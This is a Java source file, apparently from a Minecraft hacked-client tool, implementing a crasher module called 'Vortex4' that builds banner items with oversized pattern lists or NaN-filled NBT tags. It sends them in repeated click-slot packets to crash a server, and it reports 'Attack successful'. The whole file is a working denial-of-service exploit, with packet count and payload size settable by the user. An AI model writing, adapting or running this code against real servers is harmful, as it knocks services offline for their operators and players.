package us.whitedev.crashers.impl;

import de.florianmichael.vialoadingbase.ViaLoadingBase;
import it.unimi.dsi.fastutil.ints.Int2ObjectArrayMap;
import it.unimi.dsi.fastutil.ints.Int2ObjectOpenHashMap;
import net.minecraft.item.ItemStack;
import net.minecraft.item.Items;
import net.minecraft.nbt.NbtCompound;
import net.minecraft.nbt.NbtList;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.screen.slot.SlotActionType;
import us.whitedev.crashers.Crasher;
import us.whitedev.helpers.PacketHelper;
import us.whitedev.protocol.XynisProtocol;
import us.whitedev.protocol.components.data.DataComponents;
import us.whitedev.protocol.components.data.impl.DataBannerPatterns;
import us.whitedev.protocol.components.objects.ItemType;
import us.whitedev.protocol.packets.PacketCodec;
import us.whitedev.protocol.packets.play.PacketContainerClick;
import us.whitedev.utils.OptionType;
import us.whitedev.utils.OptionUtil;

import java.util.ArrayList;
import java.util.List;
import java.util.Locale;
import java.util.Random;

public class Vortex4 implements Crasher {
    private static final String METHOD_NAME = "Vortex4";
    private boolean enabled = false;

    @Override
    public void onMethod(String[] args) {
        int packets = Integer.parseInt(args[2]);
        int size = Integer.parseInt(args[3]);
        String type = args[4].toLowerCase(Locale.ROOT);
        setEnabled(true);
        msgHelper.sendMessage("Starting crashing with &f" + getName(), true);

        int protocol = ViaLoadingBase.getInstance().getTargetVersion().getVersion();
        if (XynisProtocol.SUPPORTED_PROTOCOLS.contains(protocol) && type.equals("normal")) {
            us.whitedev.protocol.components.objects.ItemStack itemStack = getDataLegitBanner(size, protocol);
            PacketCodec.sendPacket(new PacketContainerClick(protocol, 0, 1, 10,
                    PacketContainerClick.ContainerActionType.CLICK_ITEM, PacketContainerClick.ContainerAction.RIGHT_CLICK,
                    itemStack, new Int2ObjectArrayMap<>()), packets);
        } else {
            ItemStack itemStack = getBannerStack(size, type);
            for (int i = 0; i < packets; i++)
                PacketHelper.send(new ClickSlotC2SPacket(0, 0, 20, 0, SlotActionType.PICKUP_ALL, itemStack, new Int2ObjectOpenHashMap<>()));
        }

        setEnabled(false);
        msgHelper.sendMessage("Attack &asuccessful &7finished!", true);
    }

    private ItemStack getBannerStack(int size, String propType) {
        NbtCompound rootTag = new NbtCompound();
        if (propType.equals("normal")) {
            rootTag.put("BlockEntityTag", getLegitBanner(size));
        } else {
            for (int i = 0; i < size; ++i) rootTag.putDouble(String.valueOf(i), Double.NaN);
        }
        ItemStack is = new ItemStack(Items.BLUE_BANNER);
        is.setNbt(rootTag);
        return is;
    }

    private NbtCompound getLegitBanner(int size) {
        NbtCompound blockEntityTag = new NbtCompound();
        NbtList patterns = new NbtList();
        Random random = new Random();
        for (int i = 0; i < size; i++) {
            NbtCompound pattern = new NbtCompound();
            pattern.putString("Pattern", "sku");
            pattern.putInt("Color", random.nextInt(1, 13));
            patterns.add(pattern);
        }
        blockEntityTag.put("Patterns", patterns);
        blockEntityTag.putString("id", "banner");
        return blockEntityTag;
    }

    private us.whitedev.protocol.components.objects.ItemStack getDataLegitBanner(int size, int protocol) {
        List<DataBannerPatterns.BannerPattern> patternList = new ArrayList<>();
        for (int i = 0; i < size; i++)
            patternList.add(new DataBannerPatterns.BannerPattern(
                    new DataBannerPatterns.Pattern("triangle_top", ""), 1));
        DataComponents dataComponents = new DataComponents();
        dataComponents.put(new DataBannerPatterns(patternList));
        return new us.whitedev.protocol.components.objects.ItemStack(ItemType.WHITE_BANNER.getId(protocol), 1, dataComponents);
    }

    @Override public String getName() { return METHOD_NAME; }
    @Override public boolean getEnabled() { return enabled; }
    @Override public void setEnabled(boolean bool) { this.enabled = bool; }
    @Override public String getArgsUsage() { return "packets[100], size[1000], type[Normal]"; }
    @Override public String getDescription() { return "Big Size Netty Crash"; }
    @Override public List<OptionUtil> getOptions() {
        return List.of(
            new OptionUtil("Packets", OptionType.INTEGER),
            new OptionUtil("Size", OptionType.INTEGER),
            new OptionUtil("Type", OptionType.LIST, new String[]{"Normal","Overload"})
        );
    }
}
